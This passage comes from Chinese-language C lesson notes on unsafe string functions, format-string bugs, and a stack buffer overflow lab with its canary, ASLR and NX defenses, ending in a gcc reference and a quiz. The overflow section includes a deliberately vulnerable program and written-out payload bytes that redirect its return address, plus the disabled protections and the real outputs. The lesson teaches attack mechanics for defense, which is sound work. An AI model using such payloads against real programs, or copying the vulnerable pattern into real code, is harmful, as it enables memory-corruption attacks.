cat.c:17:31: warning: ‘%s’ directive writing 12 bytes into a region of size 9 [-Wformat-overflow=]
cat.c:15:9: warning: ‘__builtin_memcpy’ writing 13 bytes into a region of size 12 overflows the destination [-Wstringop-overflow=]
cat.c:16:9: warning: ‘strncat’ specified bound 12 equals destination size [-Wstringop-overflow=]
```

- 第 15 行 `strcat(path, "ttyUSB0-long")`：gcc 看得出要寫 13 byte（12 個字元＋`'\0'`）進 12 byte 的 `path`。訊息裡是 `__builtin_memcpy`，因為 gcc 把「接一個長度已知的字串常數」最佳化成了 `memcpy`。
- 第 16 行 `strncat(path, dev, sizeof(path))`：最常見的錯法，把 `n` 當成 `dst` 的大小。gcc 專門有一條警告：`specified bound 12 equals destination size`。
- 第 17 行 `sprintf(line, "device=%s", …)`：`line` 16 byte，`"device="` 用掉 7，剩 9，`%s` 要寫 12 個字元。
- 第 19 行 `gets(line)`：`<stdio.h>` 根本沒有宣告它（C11 已刪除），gcc 當成「沒宣告的函式」。
- **這些警告只在 gcc 看得出長度時才有**：`dev` 是執行時才知道的 `argv[1]`，`strcat(path, dev)` 就不會警告。所以不能靠警告，要從寫法上就不用這些函式。

**第 18 行 `printf(dev)`：格式字串漏洞（format string vulnerability）**

- `printf` 的第一個參數是**格式**，不是要印的資料。`dev` 來自使用者，如果使用者輸入 `%p %p %p`，`printf` 會照格式去拿它以為存在的參數，把堆疊和暫存器裡的值印出來（洩漏位址，第八節〈防線二：ASLR〉講的「洩漏的位址」就可能從這裡來）；`%n` 還會把「目前印了幾個字元」**寫進**某個位址。這裡只講原理，不做實驗。
- 寫法：要印一個字串，一律 `printf("%s", dev)` 或 `fputs(dev, stdout)`。gcc 的 `-Wformat-security`（Ubuntu 預設就開）會抓「格式不是字串常數、後面又沒有參數」這種寫法，就是上面第 1 行的警告。
- kernel 這一側：[deprecated.rst〈%p format specifier〉](https://docs.kernel.org/process/deprecated.html#p-format-specifier) 說 kernel 的 `%p` 預設印的是位址**雜湊過的值**，就是為了不讓訊息洩漏真正的位址。

`sprintf` 的替代品是 `snprintf`（回傳「本來要寫幾個」，可以檢查截斷）；kernel 另外有 `scnprintf`（回傳「實際寫了幾個」，適合一段一段往同一個緩衝區接）。

---

## 八、緩衝區溢位：蓋掉返回位址，以及三道防線

第七節的 `strcpy` 寫爆了，最好的情況是程式被 glibc 結束掉。[第 3 課〈關掉保護，看看下面是什麼〉](./陣列、字串與指標運算-C不檢查邊界與用gdb找segfault.md#關掉保護看看下面是什麼返回時-segfault)把返回位址蓋成了 `0x4141414141414141`，程式 segfault，並說「如果寫進去的是精心挑選的位址，程式就會跳去攻擊者想要的地方」。這一節真的做一次，再看現在的三道防線各擋哪一步。

> 這裡的實驗只攻擊自己寫的程式，在自己的機器上做，目的是看懂防線為什麼存在。
>
> 🧑‍💻 **標了「你自己操作」的三步**（〈48 byte 的垃圾〉、〈把返回位址換成 `secret` 的位址〉、〈防線一〉的 `./vuln_sp < attack.bin`）是餵攻擊輸入的實驗，Claude 不執行，要你自己在本機做。做的時候：位址用你自己 `nm` 查到的值；關 ASLR 只用 `setarch -R`，不要改 `/proc/sys/kernel/randomize_va_space`；關掉保護編出來的執行檔做完就刪。輸出跟筆記不同時，貼回來給 Claude 解釋。其他步驟（看組合語言、`readelf`、`gdb` 看 canary、`aslr.c`）不涉及攻擊，Claude 可以做。

### 堆疊上，陣列的「後面」是返回位址

[第 5 課第四節](./x86-64組合語言入門二-call與ret、堆疊框、參數與呼叫慣例.md#四堆疊框pushq-rbp-movq-rsp-rbp-與-leave)：`call` 把返回位址推進堆疊，函式開頭 `push %rbp` 再推舊的 `%rbp`，然後 `sub` 留出區域變數的空間。堆疊往**低**位址長，所以區域變數在**低**位址，返回位址在它們上面（高位址）。而陣列是從低位址往高位址寫的：**寫超過陣列的結尾，就是往返回位址的方向寫**。

`vuln.c`（檔案：[`vuln.c`](../small-project/s1-12-preproc-safety/examples/smash/vuln.c)）完整原始碼。`greet` 的 `name` 只有 16 byte，`read` 卻最多讀 64 byte（故意寫錯，模擬「長度檢查寫錯」）：

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void secret(void)
{
	puts("secret() 被呼叫了：程式沒有任何地方呼叫它");
	exit(0);
}

static void greet(void)
{
	char name[16];
	ssize_t n;

	n = read(STDIN_FILENO, name, 64);
	printf("讀了 %zd byte\n", n);
}

int main(void)
{
	greet();
	puts("正常結束");
	return 0;
}
```

先把三道防線中的兩道關掉編譯：`-fno-stack-protector`（不要 canary）、`-no-pie`（不要 PIE，程式的位址固定，ASLR 對它的程式碼沒作用）。gcc 看得出 `read` 會寫超過，編譯時就警告了：

```sh
gcc -O0 -g -fno-stack-protector -no-pie vuln.c -o vuln
```

```text
vuln.c: In function ‘greet’:
vuln.c:16:13: warning: ‘read’ writing 64 bytes into a region of size 16 overflows the destination [-Wstringop-overflow=]
   16 |         n = read(STDIN_FILENO, name, 64);
      |             ^~~~~~~~~~~~~~~~~~~~~~~~~~~~
vuln.c:13:14: note: destination object ‘name’ of size 16
   13 |         char name[16];
      |              ^~~~
In file included from vuln.c:3:
/usr/include/unistd.h:371:16: note: in a call to function ‘read’ declared with attribute ‘access (write_only, 2, 3)’
  371 | extern ssize_t read (int __fd, void *__buf, size_t __nbytes) __wur
      |                ^~~~
```

- 最後一段：glibc 在 `read` 的宣告上加了 `__attribute__((access(write_only, 2, 3)))`，意思是「第 2 個參數是要寫入的緩衝區，大小是第 3 個參數」。第四節的 `__attribute__` 又一次幫上忙。

**`greet` 的組合語言：`name` 在哪**

```sh
objdump -d --no-show-raw-insn vuln | awk '/<greet>:/,/ret/'
```

```text
00000000004011b7 <greet>:
  4011b7:	endbr64
  4011bb:	push   %rbp
  4011bc:	mov    %rsp,%rbp
  4011bf:	sub    $0x20,%rsp
  4011c3:	lea    -0x20(%rbp),%rax
  4011c7:	mov    $0x40,%edx
  4011cc:	mov    %rax,%rsi
  4011cf:	mov    $0x0,%edi
  4011d4:	call   401090 <read@plt>
  4011d9:	mov    %rax,-0x8(%rbp)
  4011dd:	mov    -0x8(%rbp),%rax
  4011e1:	mov    %rax,%rsi
  4011e4:	lea    0xe57(%rip),%rax        # 402042 <_IO_stdin_used+0x42>
  4011eb:	mov    %rax,%rdi
  4011ee:	mov    $0x0,%eax
  4011f3:	call   401080 <printf@plt>
  4011f8:	nop
  4011f9:	leave
  4011fa:	ret
```

- `4011c3`：`lea -0x20(%rbp),%rax` 是 `read` 的第 2 個參數，也就是 `name` 的位址：`name` 從 `%rbp - 0x20` 開始。
- `4011d9`：`n` 存在 `%rbp - 0x8`。
- 函式開頭 `push %rbp` 存的舊 `%rbp` 在 `%rbp` 指的那 8 byte，`call greet` 推的返回位址在 `%rbp + 8`。

畫出來（`greet` 執行到 `read` 時）：

```text
高位址
           +-------------------------------+
 %rbp+8    | 返回位址 0x401208              |  <- ret 從這裡拿位址跳回去
           | （main 裡 call greet 的下一行） |
           +-------------------------------+
 %rbp      | 舊的 %rbp（main 的）            |  <- leave 從這裡恢復 %rbp
           +-------------------------------+
 %rbp-0x8  | n                             |
           +-------------------------------+
 %rbp-0x10 | （沒用到，對齊用）               |
           +-------------------------------+
 %rbp-0x20 | name[0] ... name[15]          |  <- read 從這裡開始往上寫
           +-------------------------------+
低位址

從 name[0] 往上數：第 0～31 byte 到 %rbp 為止，第 32～39 byte 是舊 %rbp，第 40～47 byte 是返回位址
```

`read` 最多寫 64 byte，從 `name[0]` 往上寫，第 40～47 byte 就落在返回位址上。`greet` 最後的 `ret` 會把那 8 byte 當位址跳過去。

**正常輸入**

```sh
printf 'Set\n' | ./vuln; echo "exit=$?"
```

```text
讀了 4 byte
正常結束
exit=0
```

**48 byte 的垃圾：返回位址被蓋成 `CCCCCCCC`**

> 🧑‍💻 **你自己操作**：Claude 不執行這一步（餵攻擊輸入的實驗，2026-12-01 起不由 Claude 跑）。下面的輸出是第一次寫筆記時的實測。

```sh
printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBBCCCCCCCC' > junk.bin   # 32 個 A、8 個 B、8 個 C
./vuln < junk.bin; echo "exit=$?"
```

```text
讀了 48 byte
bash: line 1: 57190 Segmentation fault      (core dumped) ./vuln < junk.bin
exit=139
```

- 32 個 `A` 填滿 `name` 到 `%rbp` 之間、8 個 `B` 蓋掉舊 `%rbp`、8 個 `C` 蓋掉返回位址。`ret` 跳到 `0x4343434343434343`（`C` 是 `0x43`），那裡沒有映射，segfault（139）。（第 2 行的格式是 bash 的；zsh 印的是 `zsh: segmentation fault (core dumped)`。）
- 印出「讀了 48 byte」：`printf` 在 `ret` 之前，還沒出事。

**把返回位址換成 `secret` 的位址**

> 🧑‍💻 **你自己操作**：Claude 不執行這一步（餵攻擊輸入的實驗，2026-12-01 起不由 Claude 跑）。下面的輸出是第一次寫筆記時的實測。你的 `secret` 位址會跟下面的 `0x401196` 不同，攻擊檔的最後 8 byte 要換成你自己的值（小端序）。

```sh
nm vuln | grep " secret"
```

```text
0000000000401196 T secret
```

```sh
printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBB\x96\x11\x40\x00\x00\x00\x00\x00' > attack.bin
xxd attack.bin
./vuln < attack.bin; echo "exit=$?"
```

```text
00000000: 4141 4141 4141 4141 4141 4141 4141 4141  AAAAAAAAAAAAAAAA
00000010: 4141 4141 4141 4141 4141 4141 4141 4141  AAAAAAAAAAAAAAAA
00000020: 4242 4242 4242 4242 9611 4000 0000 0000  BBBBBBBB..@.....
讀了 48 byte
secret() 被呼叫了：程式沒有任何地方呼叫它
exit=0
```

- 最後 8 byte 是 `0x401196` 的小端序寫法（[第 2 課第三節](./C的資料在記憶體裡長怎樣-位元組、指標、位元組順序與有號無號.md#三位元組順序endianness)）：`96 11 40 00 00 00 00 00`。
- `greet` 的 `ret` 跳進 `secret`。程式裡沒有任何一行呼叫 `secret`，**輸入的資料決定了程式接下來執行哪裡**，這就是緩衝區溢位攻擊。真實的攻擊不會剛好有一個 `secret` 可以跳：早期是把機器碼（shellcode）一起塞進 `name`，再讓返回位址指回 `name`；有了 NX 之後，改成把程式裡現成的一小段一小段指令（每段以 `ret` 結尾）串起來，叫 ROP（Return-Oriented Programming，返回導向程式設計）。

下面三道防線，各擋上面這次攻擊的其中一步。

### 防線一：canary（堆疊保護）

用 Ubuntu 預設的選項（`-fstack-protector-strong` 和 PIE 都開著）重編，`greet` 的開頭和結尾多了幾行：

```sh
gcc -O0 -g vuln.c -o vuln_sp && objdump -d --no-show-raw-insn vuln_sp | awk '/<greet>:/,/ret/'
```

```text
00000000000011ea <greet>:
    11ea:	endbr64
    11ee:	push   %rbp
    11ef:	mov    %rsp,%rbp
    11f2:	sub    $0x30,%rsp
    11f6:	mov    %fs:0x28,%rax
    11ff:	mov    %rax,-0x8(%rbp)
    1203:	xor    %eax,%eax
    1205:	lea    -0x20(%rbp),%rax
    1209:	mov    $0x40,%edx
    120e:	mov    %rax,%rsi
    1211:	mov    $0x0,%edi
    1216:	call   10c0 <read@plt>
    121b:	mov    %rax,-0x28(%rbp)
    121f:	mov    -0x28(%rbp),%rax
    1223:	mov    %rax,%rsi
    1226:	lea    0xe15(%rip),%rax        # 2042 <_IO_stdin_used+0x42>
    122d:	mov    %rax,%rdi
    1230:	mov    $0x0,%eax
    1235:	call   10b0 <printf@plt>
    123a:	nop
    123b:	mov    -0x8(%rbp),%rax
    123f:	sub    %fs:0x28,%rax
    1248:	je     124f <greet+0x65>
    124a:	call   10a0 <__stack_chk_fail@plt>
    124f:	leave
    1250:	ret
```

（位址從 `0x4011b7` 變成 `0x11ea` 這種小數字，是因為這次是 PIE：`objdump` 印的是相對於載入基底的位址。）

- `11f6`、`11ff`：從 `%fs:0x28` 讀一個 8 byte 的值，放在 `%rbp - 0x8`，**緊貼在舊 `%rbp` 和返回位址的下面**（原本放在那裡的 `n` 搬到了 `%rbp - 0x28`，見 `121b`）。`%fs:0x28` 是 glibc 在程式啟動時放的一個隨機值，每個行程不同，這就是 canary（礦坑裡的金絲雀：先出事的是牠）。`1203` 把 `%rax` 清掉，不留在暫存器裡。
- `123b`～`124a`：要 `ret` 之前，把那 8 byte 讀回來，跟 `%fs:0x28` 相減，不是 0（被改過）就呼叫 `__stack_chk_fail`，印 `*** stack smashing detected ***` 並 `abort()`。[第 3 課〈下場二：被堆疊保護抓到〉](./陣列、字串與指標運算-C不檢查邊界與用gdb找segfault.md#下場二被堆疊保護抓到)看過它擋下越界，這裡是它在組合語言裡的樣子。
- 從 `name` 往上寫，要碰到返回位址就**一定先蓋過 canary**；攻擊者不知道 canary 的值，寫不回原樣。

> 🧑‍💻 **你自己操作**：Claude 不執行這一步（餵攻擊輸入的實驗，2026-12-01 起不由 Claude 跑）。下面的輸出是第一次寫筆記時的實測。

```sh
./vuln_sp < attack.bin; echo "exit=$?"
```

```text
讀了 48 byte
*** stack smashing detected ***: terminated
exit=134
```

- 返回位址還是被改了，但 `ret` 之前就被抓到，沒有跳過去。
- `-fstack-protector-strong` 不是每個函式都加：只加在有區域陣列、或有區域變數被取位址（`&x`）的函式上，因為只有這種函式的堆疊會被「寫超過」。`-fstack-protector-all` 每個函式都加，`-fstack-protector` 只加在有 `char` 陣列（8 byte 以上）的函式。kernel 用 `CONFIG_STACKPROTECTOR_STRONG`，同一套機制。

**canary 的最低 byte 一定是 0**

```sh
for i in 1 2 3; do gdb -q -batch -ex 'break main' -ex 'run abc' -ex 'x/gx $fs_base+0x28' ./over0 2>/dev/null | tail -1; done
```

```text
0x7ffff7f9e768:	0x79e7a149d9411200
0x7ffff7f9e768:	0x025c8f079ab81c00
0x7ffff7f9e768:	0x2cd8367c8d347100
```

- `$fs_base + 0x28` 就是 `%fs:0x28` 那一格。三次執行的值都不同（gdb 會關掉 ASLR，所以位址 `0x7ffff7f9e768` 一樣，但值是隨機的），**最低的 byte 永遠是 `00`**。
- 這是 glibc 故意的：小端序下最低 byte 存在最低位址，也就是 canary 最先被往上寫到的那個 byte。用 `strcpy`、`printf("%s")` 這類「碰到 `'\0'` 就停」的函式，**讀不出**也**寫不進**一個中間帶 0 的值。代價就是第七節〈剛好多 1 byte 時〉看到的：多寫的 `'\0'` 剛好等於原本的值，檢查不出來。

### 防線二：ASLR（位址空間配置隨機化）

攻擊檔裡寫死了 `secret` 的位址 `0x401196`。如果每次執行位址都不一樣，攻擊者就不知道要填什麼。`aslr.c`（檔案：[`aslr.c`](../small-project/s1-12-preproc-safety/examples/smash/aslr.c)）完整原始碼，印四種位址：

```c
#include <stdio.h>
#include <stdlib.h>

void secret(void)
{
}

int main(void)
{
	int local;
	int *heap = malloc(sizeof(int));

	printf("secret %p\n", (void *)secret);
	printf("stack  %p\n", (void *)&local);
	printf("heap   %p\n", (void *)heap);
	printf("puts   %p\n", (void *)puts);
	free(heap);
	return 0;
}
```

**預設（PIE）執行兩次：四個位址全變**

```sh
gcc -Wall -Wextra aslr.c -o aslr && ./aslr && echo && ./aslr
```

```text
secret 0x60c7d1b881a9
stack  0x7ffc7f4228ac
heap   0x60c7ebbca2a0
puts   0x70e419c87cc0

secret 0x62b21e2901a9
stack  0x7ffcd52190bc
heap   0x62b25d7d12a0
puts   0x6ffc34a87cc0
```

- 程式本身（`secret`）、堆疊、堆積、共享函式庫（`puts`）四塊的起點各自隨機。只有最後 3 個十六進位數（`1a9`、`cc0`、`2a0`）不變：隨機的單位是一個分頁（4096 ＝ `0x1000`），分頁裡的偏移不變。
- kernel 的開關是 `/proc/sys/kernel/randomize_va_space`，本機是 `2`（全部隨機；`1` 不隨機堆積的 `brk` 區，`0` 全關）。PIE 和 ASLR 的關係在[第 7 課第十二節第 17 章](./靜態與動態函式庫-ar與.a、-fPIC與.so、執行時怎麼找到.so.md#17--fpie-跟--fpic-fno-pie-差在哪要不要提防符號插入以及-pie-是為了-aslr)：程式要編成 PIE，`secret` 所在的程式碼本身才能被搬到隨機的位址。

**`setarch -R` 關掉這個行程的 ASLR：兩次一樣**

```sh
setarch -R ./aslr && echo && setarch -R ./aslr
```

```text
secret 0x5555555551a9
stack  0x7fffffffd55c
heap   0x5555555592a0
puts   0x7ffff7c87cc0

secret 0x5555555551a9
stack  0x7fffffffd55c
heap   0x5555555592a0
puts   0x7ffff7c87cc0
```

- gdb 預設就是這樣跑程式的（`set disable-randomization on`），所以 gdb 裡的位址每次都一樣、都是 `0x5555…`。

**`-no-pie`：程式本身的位址固定**

```sh
gcc -no-pie aslr.c -o aslr_nopie && ./aslr_nopie | head -1 && ./aslr_nopie | head -1
```

```text
secret 0x401196
secret 0x401196
```

- 這就是上面攻擊能成功的原因之一：`vuln` 是 `-no-pie` 編的，`secret` 永遠在 `0x401196`。
- ASLR 不是絕對的：程式如果把某個位址印出來（例如格式字串 bug 洩漏了堆疊上的返回位址），攻擊者用「洩漏的位址 − 已知的偏移」就能算出基底。

### 防線三：NX（不可執行的堆疊）

```sh
readelf -lW vuln | grep GNU_STACK
```

```text
  GNU_STACK      0x000000 0x0000000000000000 0x0000000000000000 0x000000 0x000000 RW  0x10
```

```sh
gcc -O0 -fno-stack-protector -no-pie -z execstack vuln.c -o vuln_x 2>/dev/null && readelf -lW vuln_x | grep GNU_STACK
```

```text
  GNU_STACK      0x000000 0x0000000000000000 0x0000000000000000 0x000000 0x000000 RWE 0x10
```

**執行中，從 `/proc/<pid>/maps` 看堆疊的權限**

```sh
(sleep 2 | ./vuln >/dev/null &); sleep 0.5; grep stack /proc/$(pgrep -n -x vuln)/maps
(sleep 2 | ./vuln_x >/dev/null &); sleep 0.5; grep stack /proc/$(pgrep -n -x vuln_x)/maps
```

```text
7fff3b497000-7fff3b4b9000 rw-p 00000000 00:00 0                          [stack]
7ffe98fda000-7ffe98ffc000 rwxp 00000000 00:00 0                          [stack]
```

- ELF 的 `GNU_STACK` 程式標頭不佔任何內容（大小都是 0），只用最後的旗標告訴 kernel「這個程式的堆疊要不要可執行」。預設 `RW`：可讀寫、**不可執行**；`-z execstack` 變成 `RWE`。
- kernel 照它設定堆疊那幾頁的權限：`rw-p` 對 `rwxp`。CPU 的分頁表每一頁有一個 NX（No-eXecute）位元，跳到 NX 頁上的指令會直接發生 page fault，kernel 送 `SIGSEGV`。
- 所以「把機器碼塞進 `name`、再跳回 `name`」這招在預設的程式上行不通，這就是 ROP 出現的原因：只跳到**已經可以執行**的程式碼（`.text`、libc）裡。對付 ROP 的是 ASLR（不知道那些程式碼在哪）和 `-fcf-protection`（Intel CET：`endbr64` 標記「可以被間接跳過來的地方」與影子堆疊；本課每個函式開頭的 `endbr64` 就是它，本機核心與 glibc 是否真的啟用影子堆疊，本課沒有實測）。

### 三道防線各擋哪一步

| 攻擊的步驟 | 防線 | 怎麼擋 | 怎麼關（只在實驗時） |
|---|---|---|---|
| 從陣列往上寫，蓋到返回位址 | FORTIFY（`-D_FORTIFY_SOURCE`，`-O1` 以上） | 編譯器知道目的地大小時，複製前先檢查 | `-O0` 或 `-U_FORTIFY_SOURCE` |
| `ret` 拿被改過的返回位址 | canary（`-fstack-protector-strong`） | `ret` 前檢查返回位址下面的隨機值 | `-fno-stack-protector` |
| 要知道跳去哪個位址 | ASLR（kernel）＋ PIE（`-fPIE -pie`） | 每次執行位址都不同 | `setarch -R`、`-no-pie` |
| 跳去執行塞進來的機器碼 | NX（`GNU_STACK` 沒有 `E`） | 堆疊、堆積不能執行 | `-z execstack` |

**根本的解法還是第七節**：不要讓陣列被寫超過。這些防線都是「萬一寫超過了」的補救，而且 canary 和 FORTIFY 都只會讓程式**結束**，服務照樣中斷。

---

## 九、本課用到的工具、選項與完整清單

### `gcc`：本課用到的選項

這裡只列本課用到的 17 個；`gcc` 的選項有上千個，完整清單見 `man gcc`。

| 選項 | 做什麼 | 本課在哪 |
|---|---|---|
| `-E` | 只做前處理，結果印到標準輸出 | 第二～五節 |
| `-P` | 搭配 `-E`：不印 `# 行號 "檔名"` 標記 | 第二～五節 |
| `-dM` | 搭配 `-E`：只印出所有巨集定義（含編譯器預先定義的） | 第七節查 `_FORTIFY_SOURCE` |
| `-D名字[=值]`、`-U名字` | 從命令列定義／取消定義巨集 | 第五節 |
| `-std=gnu17`（預設）、`-std=c99 -pedantic` | 用哪一版 C；`gnu` 開頭的允許 GNU 擴充 | 第四節 |
| `-Wmultistatement-macros` | 巨集展開成好幾個敘述、只有一部分被 `if` 管到時警告（`-Wall` 包含） | 第二節 |
| `-Wformat`、`-Wunused-result`、`-Wreturn-type` | 跟 `__attribute__` 搭配的警告（前兩個 `-Wall` 包含，`-Wunused-result` 預設就開） | 第四節 |
| `-Wstringop-overflow`、`-Wstringop-truncation`、`-Wformat-truncation`、`-Wformat-overflow` | 編譯時看得出會寫超過／截斷時警告 | 第七、八節 |
| `-Wformat-security`（Ubuntu 預設） | 格式不是字串常數、後面又沒有參數時警告（`printf(dev)`） | 第七節 |
| `-pedantic`（`-Wpedantic`） | 用到標準 C 沒有的擴充就警告（`typeof`、空的 `struct`、`__VA_OPT__`） | 第三、四節 |
| `-fstack-protector-strong`（Ubuntu 預設）、`-fstack-protector`、`-fstack-protector-all`、`-fno-stack-protector` | canary 加在哪些函式 | 第八節 |
| `-D_FORTIFY_SOURCE=1／2／3` | glibc 的 `_chk` 檢查；Ubuntu 在 `-O1` 以上自動定成 3 | 第七節 |
| `-fPIE -pie`（Ubuntu 預設）、`-no-pie` | 程式本身要不要能被載到隨機位址 | 第八節 |
| `-z execstack` | 傳給連結器：堆疊標成可執行（`GNU_STACK` 變 `RWE`） | 第八節 |
| `-fcf-protection`（Ubuntu 預設 `full`） | Intel CET：函式開頭加 `endbr64` | 第八節 |
| `-fsanitize=address` | ASan | 第七節 |
| `-O0`、`-O2` | 最佳化等級 | 第五～七節 |

查本機 gcc 預設加了哪些選項：`echo 'int main(){}' | gcc -x c - -###` 印出 gcc 會執行的每個指令，不真的執行。本機實測：傳給 `cc1`（編譯器本體）的那一行有 `-fstack-protector-strong`、`-fstack-clash-protection`、`-fcf-protection`；傳給 `collect2`（連結器）的那一行有 `-pie`、`-z now`、`-z relro`。`-fPIE` 不會出現在這裡，它是 gcc 建置時就設好的預設值（`gcc -v` 的設定裡有 `--enable-default-pie`），用 `gcc -Q --help=common | grep PIE` 才看得到 `-fPIE [enabled]`。`_FORTIFY_SOURCE` 用 `gcc -O1 -dM -E -x c /dev/null | grep FORTIFY` 查：`-O0` 沒有，`-O1`、`-O2` 是 `3`。

### 前處理指示詞與運算子

| 類別 | 全部 |
|---|---|
| 定義 | `#define`、`#undef` |
| 條件 | `#if`、`#ifdef`、`#ifndef`、`#elif`、`#else`、`#endif`；C23 新增 `#elifdef`、`#elifndef`；運算子 `defined`；C23 還有 `__has_include` |
| 引入 | `#include`；GNU 的 `#include_next`（找下一個同名標頭檔，glibc 用） |
| 其他 | `#error`（編譯失敗並印訊息）、`#warning`（C23 標準化）、`#pragma`（編譯器專用指令，例如 `#pragma once`）、`#line`（改行號，產生程式碼的工具用） |
| 巨集裡的運算子 | `#`（字串化）、`##`（黏貼）；可變參數巨集 `#define f(x, ...)` 的 `__VA_ARGS__`（「其餘引數」）、GNU 的 `, ##__VA_ARGS__`（空的時候吃掉前面的逗號）、C23 的 `__VA_OPT__(…)`，見第三節〈可變參數巨集〉 |
| 預先定義的巨集 | `__FILE__`、`__LINE__`、`__func__`（這個其實是變數）、`__DATE__`、`__TIME__`、`__COUNTER__`（GNU）……；本機全部列出：`gcc -dM -E -x c /dev/null` |

完整說明在 gcc 的〈The C Preprocessor〉手冊（`cpp` 的 info 頁；本機沒有安裝 info 文件，線上版 <https://gcc.gnu.org/onlinedocs/cpp/>）。

### GNU 擴充與 `__attribute__`

本課用了 `typeof`、`({ })`、`__auto_type`／`auto`、內建函式 `__builtin_types_compatible_p`、空的 `struct`（大小 0），C11 標準的 `_Generic` 與 `_Static_assert`（第四節〈編譯期的型別檢查〉），以及 `format`、`noreturn`、`warn_unused_result`、`unused`、`access`（glibc 的 `read`）5 個屬性（第 10 課用過 `packed`）。gcc 的屬性分函式、變數、型別、敘述幾類，各有幾十個，完整清單見 gcc 手冊〈Function Attributes〉、〈Variable Attributes〉、〈Type Attributes〉（<https://gcc.gnu.org/onlinedocs/gcc/Attribute-Syntax.html>）。kernel 7.0 的 [`include/linux/compiler_attributes.h`](https://github.com/torvalds/linux/blob/v7.0/include/linux/compiler_attributes.h) 把 kernel 用到的包成 44 個短名字的巨集（本機 Ubuntu 的標頭檔多一個 `__noipa`，45 個），每個都有註解並連到 gcc 手冊，讀 kernel 時查這個檔最快。

### 字串與記憶體函式

`<string.h>` 的完整清單：`man 3 string` 列出 `str*` 家族，`man 3 strcpy`、`man 3 strncpy`、`man 3 strlcpy`、`man 3 memcpy`、`man 3 memmove` 各一頁。本課的 11 個在第七節總表（`gets` 在 glibc 的 C11 以後模式不宣告，`man 3 gets` 還在）。kernel 這一側的替代品：`strscpy`、`strscpy_pad`、`memtostr`、`strtomem`、`memcpy_and_pad`、`scnprintf`，說明在 [deprecated.rst](https://docs.kernel.org/process/deprecated.html#strncpy)。

### 觀察工具

| 工具 | 本課用途 |
|---|---|
| `nm` | 看 `static inline` 函式有沒有留下 `t` 符號、`secret` 的位址 |
| `objdump -d --no-show-raw-insn` | 看 canary 的那幾行 |
| `readelf -lW` | 看 `GNU_STACK` 的旗標 |
| `/proc/<pid>/maps` | 執行中的堆疊權限 `rw-p`／`rwxp` |
| `gdb`：`x/gx $fs_base+0x28` | 看 canary 的值 |
| `setarch -R` | 對一個行程關掉 ASLR |
| `xxd` | 看攻擊檔的每個 byte |

---

## 十、動手作業

作業在 [`small-project/s1-12-preproc-safety/README.md`](../small-project/s1-12-preproc-safety/README.md)：預測幾個新巨集的展開結果、找出巨集與 `if`／`else` 的錯、用 `#` 與 `##` 預測輸出、判斷三種標頭檔寫法各會怎樣、預測 `IS_ENABLED` 與 `#ifdef` 在三種設定下的結果、預測 `strncpy`／`snprintf`／`strlcpy` 的結果、從組合語言算出要幾 byte 才能蓋到返回位址、預測 `_Generic` 選中哪一個與 `static_assert` 擋下哪一行；最後寫一個照 kernel 規格的 `strscpy`。

---

## 自我測驗

> 參考答案寫在每題下面，HTML 版預設收起；作答時先不要打開，寫完再對答案。這份測驗**不另外作答**，而且**按節**排進[複習排程](../learning/複習排程.md)（2026-12-01 起）：作業裡某一節的小題全部過關，這一節的測驗小題當天排進去，第一次作答在隔天的 `review/` 複習檔。題目也列在 [`small-project/s1-12-preproc-safety/quiz.md`](../small-project/s1-12-preproc-safety/quiz.md) 當目錄。
>
> 照新題型出題（`CLAUDE.md` 筆記撰寫規範第 10 點〈題型〉）：大多數小題只問**結果**（值、那一行、反例），寫幾個值或一兩行就好；每個大題最多一個小題問「決定它的是哪一個機制」，寫一句就好。

1. 巨集展開。
   ```c
   #include <stdio.h>

   #define HALF(x)		x / 2
   #define TRIPLE(x)	((x) + (x) + (x))

   int main(void)
   {
   	int k = 4;

   	printf("%d\n", HALF(10 + 6));
   	printf("%d\n", 100 / HALF(10));
   	printf("%d %d\n", TRIPLE(k++), k);
   	return 0;
   }
   ```
   (1) 【預測題】第 1、2 個 `printf` 各印多少？(2) 【預測題】只改 `HALF` 那一行，讓前兩行印出「把引數真的除以 2」的結果（8 與 20），寫出改好的那一行。(3) 【回想題】第 3 個 `printf` 的 `TRIPLE(k++)` 為什麼不能用？決定它出問題的是巨集的哪一個性質？寫一句。

   > **參考答案**（核心關鍵＋詳細說明）
   >
   > **1-1**【[第二節〈陷阱 ①〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#陷阱-①參數沒加括號整體沒加括號)】
   >
   > **核心關鍵**（答到這幾點就算對）：
   >
   > 1. `13`、`5`。
   >
   > **詳細說明**：`HALF(10 + 6)` 展開成 `10 + 6 / 2` ＝ `10 + 3` ＝ 13（參數沒加括號）。`100 / HALF(10)` 展開成 `100 / 10 / 2`，`/` 由左往右算 ＝ `10 / 2` ＝ 5（整體沒加括號）。本機實測兩行是 `13`、`5`。
   >
   > **1-2**【同上】
   >
   > **核心關鍵**：
   >
   > 1. `#define HALF(x)	((x) / 2)`。
   >
   > **詳細說明**：參數加括號修第 1 行（`(10 + 6) / 2` ＝ 8），整體加括號修第 2 行（`100 / ((10) / 2)` ＝ 20）。
   >
   > **1-3**【[第二節〈陷阱 ②〉](../html/c/前處理器與安全的C-巨集陷阱、typeof、條件編譯、static-inline、字串函式與緩衝區溢位.html#陷阱-②參數被算兩次)】
   >
   > **核心關鍵**：
   >
   > 1. 巨集把引數的原文貼進去，`k++` 在展開結果裡出現三次，被算三次（同一個運算式裡改 `k` 三次，而且同時又讀 `k`，是未定義行為）。
   >
   > **詳細說明**：`((k++) + (k++) + (k++))` 三個 `k++` 之間沒有順序點，對同一個變數改三次是未定義行為；`printf` 的另一個引數 `k` 也沒有規定先算還是後算。所以這一行連「會印什麼」都沒有保證，只能說「不能這樣用」。要嘛別傳有副作用的引數，要嘛改成 `static inline int triple(int x)`。

2. 多個敘述的巨集。
   ```c
   #include <stdio.h>

   #define LOG_AND_COUNT(msg)	puts(msg); count++

   static int count;

   int main(int argc, char **argv)
   {
   	(void)argv;
   	if (argc > 1)
   		LOG_AND_COUNT("got args");
   	printf("count = %d\n", count);
   	return 0;
   }
   ```
   (1) 【預測題】不給任何參數執行（`./a.out`），印出哪幾行？(2) 【預測題】把巨集改成 `#define LOG_AND_COUNT(msg)	{ puts(msg); count++; }`，再在 `LOG_AND_COUNT("got args");` 下面加兩行 `else` ／ `puts("no args");`。編譯的結果是什麼（成功，或錯在哪一行、錯誤訊息的意思）？(3) 【預測題】只改巨集那一行，讓 (2) 的程式能編過、行為正確，寫出那一行。

